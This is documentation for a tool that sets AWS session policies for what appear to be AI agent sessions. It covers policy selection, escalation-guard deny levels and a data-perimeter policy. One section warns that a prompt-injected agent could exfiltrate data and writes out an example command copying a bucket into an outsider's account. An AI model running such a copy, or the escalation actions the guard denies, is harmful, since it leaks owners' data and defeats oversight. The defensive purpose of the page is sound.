# Session policies

A session policy decides what a session may do in each AWS account. You choose it per session and profile; the Cactus role in each account is the ceiling.

**Topics**

- [How permissions are decided](#how-permissions-are-decided)
- [Choosing a session policy](#choosing-a-session-policy)
- [Inline policies](#inline-policies)
- [Keeping data in your accounts](#keeping-data-in-your-accounts)
- [Escalation guard](#escalation-guard)
- [Size limits](#size-limits)
- [How it works](#how-it-works)

## How permissions are decided

A session may do what both the role and its session policies allow, minus the denies.

| Layer | Set by | Example |
|---|---|---|
| Role policy (the ceiling) | [`cactus setup`](aws-setup.md), once per account | `PowerUserAccess` |
| Session policies | You: up to 10 managed policies (stored in AWS), one inline JSON document | `ReadOnlyAccess` (the default) |
| Denies | The role, and Cactus: role assumption, changes to the session's own role, and the escalation guard when on | `sts:AssumeRole*` |

Granted [permission requests](permission-requests.md) join the inline policy, under the same ceiling and denies.

**Role assumption is always denied**, so a session cannot assume another role and leave its policies behind. The role deployed by `cactus setup` denies it itself, together with any change to the role (its policies, boundary, trust, deletion). At start, Cactus checks what the role denies with IAM's policy simulator: when the role denies both, the session policy leaves the deny out and keeps its room for your statements. Otherwise (another role, an older deployment of the Cactus role, a profile's [own role](cli.md#without-the-cactus-role), or a check the host profile is not allowed to run), the session policy carries the deny. The table before the start shows which: `(deny sts:AssumeRole* only)` or `(none: the role denies sts:AssumeRole*)`.

## Choosing a session policy

**For one session**, use `-p` or the Web UI form:

```bash
cactus ~/proj -p default=poweruser                          # a short form, a name or an ARN
cactus ~/proj -p dev=readonly -p dev=AWSLambda_FullAccess    # two policies for one profile
```

**By default**, the configuration decides: `-p PROFILE=POLICY` first, then the first rule matching the profile name, then `default`. With `default: null`, a profile no rule matches stops the session.

```yaml
policies:
  default:
    managed: [ReadOnlyAccess]
  rules:
    - match: "prod-*"
      managed: [job-function/ViewOnlyAccess]
    - match: ["dev-*", sandbox]
      managed: [ReadOnlyAccess, AWSLambda_FullAccess]
      inline: ~/.cactus/policies/dev-extra.json
```

**Policy names:**

- An **ARN** is used as is.
- A **name** is an AWS managed policy, paths included (`job-function/ViewOnlyAccess`), else a customer managed policy in that account.
- A **short form** ignores case and punctuation and adds `Access` when needed: `readonly`, `poweruser`, `viewonly`, `admin`, `securityaudit`. If several policies fit, Cactus names them and stops.

Name lookups need `iam:GetPolicy` and `iam:ListPolicies` on your own profile.

## Inline policies

An inline policy ([example](../examples/policies/dev-extra.json)) comes from a rule's `inline:`, or from `--policy-file [PROFILE=]PATH`, which replaces the rule's document for the matching profiles. Cactus checks it locally and adds its own denies. A rule with no `Allow` is an error.

## Keeping data in your accounts

Anyone can create an S3 bucket, a queue or a topic, and the [network allowlist](egress.md) lets AWS through. With the session's credentials, an agent (or a prompt injection steering it) could copy your data into someone else's account: `aws s3 cp s3://yours/data s3://theirs/data` copies inside AWS, without the data passing through the proxy. A data perimeter denies writes to resources that belong to another account:

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Sid": "KeepDataInThisAccount",
    "Effect": "Deny",
    "Action": ["s3:PutObject", "sqs:SendMessage", "sns:Publish", "lambda:InvokeFunction", "events:PutEvents",
               "kinesis:PutRecord", "kinesis:PutRecords", "firehose:PutRecord", "firehose:PutRecordBatch",
               "dynamodb:PutItem", "dynamodb:BatchWriteItem"],
    "Resource": "*",
    "Condition": {"StringNotEquals": {"aws:ResourceAccount": "${aws:PrincipalAccount}"}}
  }]
}
```

Use it as a rule's inline policy ([the file](../examples/policies/data-perimeter.json)), next to its managed policies. If the rule already has an inline file, add the statement to it: a rule has one.

```yaml
policies:
  default:
    managed: [PowerUserAccess]
    inline: ~/.cactus/policies/data-perimeter.json
```

- `${aws:PrincipalAccount}` is the account the session works in, so one file serves every account.
- Writes to your other accounts are denied too. If sessions must write to, say, a central bucket of your organization, compare organizations instead: `"aws:ResourceOrgID": "${aws:PrincipalOrgID}"`.
- Add an action only if its service sets `aws:ResourceAccount` (the [Service Authorization Reference](https://docs.aws.amazon.com/service-authorization/latest/reference/reference.html) says which). Without the key, the condition matches and the action is denied on your own resources too.
- It takes about 400 of the 2,048 inline characters ([Size limits](#size-limits)).
- **What it does not stop:** requests signed with other keys (someone else's, handed to the agent, or a presigned URL), and changes to your own resources that expose them (a public bucket policy, a shared snapshot). The first need a network that inspects TLS; the second, a narrower session policy or your organization's SCPs.

## Escalation guard

The guard adds denies against privilege escalation (using access to gain more) to the inline policy. A deny always wins, so nothing it denies can be granted back during the session.

| Level | Also denies | Use it when |
|---|---|---|
| `off` (default) | Role assumption only | The session policy is already narrow |
| `low` | Users, keys, certificates and identity providers that outlive the session; `cloudtrail:StopLogging`, `DeleteTrail` | Building and deploying (`iam:PassRole` and IAM policy edits stay) |
| `medium` | `iam:PassRole`, creating roles, changing IAM policies, trust policies, boundaries, Identity Center assignments | No IAM changes (blocks code that creates or passes roles) |
| `high` | Running code as an existing role: Lambda, Glue, SSM and ECS exec, EC2 Instance Connect, CodeBuild, CloudFormation, EC2 user data and launch templates, SageMaker presigned URLs | Reviewing or operating, not building |

Set the default with `escalation_guard:`, per session with `--escalation-guard` or the slider under **Launch options → AWS** in the Web UI.

**Automatic `medium`.** When a profile's session policy *and* its role both allow IAM escalation (typically `AdministratorAccess`), Cactus raises that profile to `medium`. The terminal asks first (Enter means yes); the Web UI marks the session with a yellow triangle. `PowerUserAccess` and `ReadOnlyAccess` never trigger it. Whatever the answer, and even with a level chosen for the session, such a session also gets a deny on changing its own role, unless the role already denies it: rewriting the role's policies would drop its denies, or the [revocation](permission-requests.md) of the session's credentials.

Turning off Config, GuardDuty or Security Hub is left to your organization's service control policies (SCPs).

## Size limits

AWS limits the inline session policy to 2,048 characters, and the whole session token (all policies, compressed) to a size Cactus shows as a percentage. Cactus warns above 80% of either. Guard levels have a fixed budget (at most 256, 576 and 1,024 characters), so grants always fit. If space runs out, prefer a managed policy ARN to a long inline document.

## How it works

Why it is built this way: [AWS access](design/overview.md#aws-access), in [Architecture and design](design/overview.md).
